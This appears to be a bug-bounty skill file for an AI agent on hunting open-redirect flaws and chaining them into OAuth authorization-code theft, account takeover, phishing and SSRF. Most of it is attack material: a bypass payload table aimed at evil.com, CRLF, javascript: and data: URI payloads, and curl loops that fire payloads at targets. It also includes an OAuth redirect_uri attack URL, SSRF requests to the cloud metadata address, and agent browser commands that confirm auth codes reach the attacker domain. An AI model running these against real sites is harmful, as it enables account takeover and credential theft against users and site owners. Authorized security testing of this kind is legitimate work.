---
name: hunt-open-redirect
description: Hunt Open Redirect — all types including low-impact, chained to OAuth token theft → ATO, phishing chains. URL parameter manipulation, JavaScript redirect, meta refresh, header injection. Use when hunting redirect bugs or building ATO chains.
sources: hackerone_public, github
---

# HUNT-OPEN-REDIRECT — Open Redirect

## Crown Jewel Targets

Open redirect alone is Low. Chained to OAuth = Critical (ATO).

**Highest-value chains:**
- **Open redirect → OAuth auth code theft** — redirect_uri contains open redirect on trusted domain → auth code sent to attacker → ATO
- **Open redirect → phishing** — users trust the URL because it starts with target.com
- **Open redirect → SSRF escalation** — if redirect followed server-side → SSRF
- **Open redirect → session fixation** — force user to login endpoint with pre-set session

---

## Attack Surface Signals

```
?redirect=
?next=
?url=
?return=
?returnTo=
?continue=
?dest=
?destination=
?go=
?forward=
?location=
?target=
?redir=
?redirect_uri=
?callback=
?checkout_url=
?success_url=
?cancel_url=
/logout?returnTo=
/login?next=
/sso?callback=
```

---

## Bypass Table

| Technique | Payload |
|-----------|---------|
| Basic | `https://evil.com` |
| Protocol relative | `//evil.com` |
| Bare `https:` | `https:evil.com` (no slashes) |
| Backslash bypass | `/\\evil.com` |
| Mixed slash | `\/\/evil.com/` or `/\/evil.com/` |
| At-sign confusion | `https://target.com@evil.com` |
| At-sign URL-encoded | `https://target.com%40evil.com` |
| Double slash | `//evil.com/%2F..` |
| URL encoding | `%2Fevil.com` |
| Null byte | `evil.com%00target.com` |
| Parameter pollution | `?next=target.com&next=evil.com` |
| Folder as domain | `/folder/www.evil.com` |
| Query confusion | `?redir=target.com?evil.com` |
| Fragment anchor | `?redir=target.com%23evil.com` |
| Unicode fullwidth dot | `evil%E3%80%82com` |
| Unicode homoglyph | `http://ⓔⓥⓘⓛ.ⓒⓞⓜ` |
| Degree symbol | `?redir=target.com/°evil.com` |
| Split Unicode norm | `https://evil.c℀.example.com` |
| Whitespace | `evil.com%09` or `%20` |
| CRLF CR bypass | `?redir=/%0d/evil.com` |
| CRLF in URL | `evil.com%0d%0aLocation: https://attacker.com` |
| JavaScript URI | `javascript:window.location='https://evil.com'` |
| Data URI | `data:text/html,<script>window.location='https://evil.com'</script>` |
| Subdomain whitelist | `https://target.com.evil.com` |
| Fragment | `https://evil.com#.target.com` |

---

## Step-by-Step Hunting Methodology

### Phase 1 — Discover Redirect Parameters
```bash
# Extract all redirect candidates from crawl
cat $RECON_BASE/$TARGET/urls.txt | gf redirect > $RECON_BASE/$TARGET/redirect-candidates.txt
wc -l $RECON_BASE/$TARGET/redirect-candidates.txt

# Less common param names
grep -E "(\?|&)(return|next|dest|go|forward|location|to|jump|target|out|link|logout)" \
  $RECON_BASE/$TARGET/urls.txt >> $RECON_BASE/$TARGET/redirect-candidates.txt

# Hidden redirect discovery via login trick:
# 1. Register and log in as a user
# 2. Copy the profile page URL (e.g. /accounts/profile)
# 3. Logout, clear cookies, go to homepage
# 4. Paste the profile URL in the address bar
# 5. After being redirected to login, check for redirect params (next, retUrl, etc.)
# 6. Test those params with an external domain
```

### Phase 2 — Basic Test
```bash
COLLAB="https://evil.com"
cat $RECON_BASE/$TARGET/redirect-candidates.txt | qsreplace "$COLLAB" | while read url; do
  LOC=$(curl -s -I --max-redirs 0 "$url" | grep -i "^location:")
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" --max-redirs 0 "$url")
  [ -n "$LOC" ] && echo "$STATUS | $LOC | $url"
done
```

### Phase 3 — Bypass Techniques
```bash
BASE_URL="https://$TARGET/redirect?url="
PAYLOADS=(
  "https://evil.com"
  "//evil.com"
  "/\\evil.com"
  "https://$TARGET@evil.com"
  "https://evil.com%23.$TARGET"
  "https://evil.com%09"
)
for P in "${PAYLOADS[@]}"; do
  LOC=$(curl -s -I --max-redirs 0 "${BASE_URL}${P}" | grep -i "^location:")
  echo "$P → $LOC"
done
```

### Phase 4 — OAuth Chain Test
```bash
# If target has OAuth, check if redirect_uri accepts open redirect
grep -i "oauth\|authorize\|redirect_uri" $RECON_BASE/$TARGET/urls.txt | head -20

# Construct OAuth URL with open redirect as redirect_uri
# Normal: redirect_uri=https://target.com/callback
# Attack: redirect_uri=https://target.com/redirect?url=https://evil.com
OAUTH_URL="https://$TARGET/oauth/authorize"
curl -sv "$OAUTH_URL?response_type=code&client_id=CLIENT_ID&redirect_uri=https://$TARGET/redirect%3Furl%3Dhttps%3A%2F%2Fevil.com" 2>&1 | grep -i "location:"
```

### Phase 5 — Server-Side Redirect (SSRF escalation)
```bash
# If the app fetches the redirect target server-side (302 fetch follow)
curl -s "https://$TARGET/proxy?url=https://evil.com/redirect-to-169.254.169.254/latest/meta-data/"

# Or: if app makes HTTP request to the redirect destination
curl -s "https://$TARGET/fetch?url=http://169.254.169.254/latest/meta-data/" \
  -H "Cookie: $SESSION"
```

---

## Automation
```bash
# openredirex
pip3 install openredirex
openredirex -l $RECON_BASE/$TARGET/redirect-candidates.txt -p evil.com

# gf + qsreplace
cat $RECON_BASE/$TARGET/urls.txt | gf redirect | qsreplace "https://evil.com" | \
  xargs -I{} curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" --max-redirs 0 {}
```

---

## Chain Table

| Open redirect finding | Chain to | Impact |
|----------------------|----------|--------|
| Any open redirect | OAuth redirect_uri bypass | Auth code theft → ATO |
| Any open redirect | Phishing URL with target domain | Social engineering |
| Server-side redirect | SSRF via followed redirect | Internal service access |
| Logout redirect | Session fixation | Force login with known session |

---

## Validate with headed browser

Before confirming exploitability, use the browser to validate in a real browser context. The AI Agent navigates a real Chromium instance to test client-side behavior that curl/Burp cannot simulate:

```bash
# Verify browser follows redirect to attacker URL
openswarm-browser "Navigate to https://target.com/redirect?url=https://evil.com and confirm the browser lands on evil.com"

# Check if redirect works in OAuth flow context
openswarm-browser "Start OAuth flow at https://target.com/oauth/authorize?redirect_uri=https://target.com/redirect?url=https://evil.com and verify the auth code is sent to evil.com"

# Direct extraction (no API key needed)
openswarm-browser extract <url> "<js_expression>"
```

Use direct `navigate`/`extract` commands when no AI agent is needed. Use the AI Agent (requires API key) for autonomous multi-step validation.

## Validation

- ✅ Location header in response points to evil.com (your controlled domain)
- ✅ Browser follows redirect to attacker-controlled page

**Severity:**
- Redirect alone: Low (most programs)
- Chains to OAuth code theft → ATO: High/Critical
- Chains to phishing with brand name: Low-Medium
- Server-side → SSRF: High
- CVSS 3.1: High (8.1 AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N) — OAuth code theft chain
- CVSS 3.1: High (7.5 AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N) — server-side SSRF chain
- CVSS 3.1: Low (3.4 AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:L/A:N) — standalone redirect
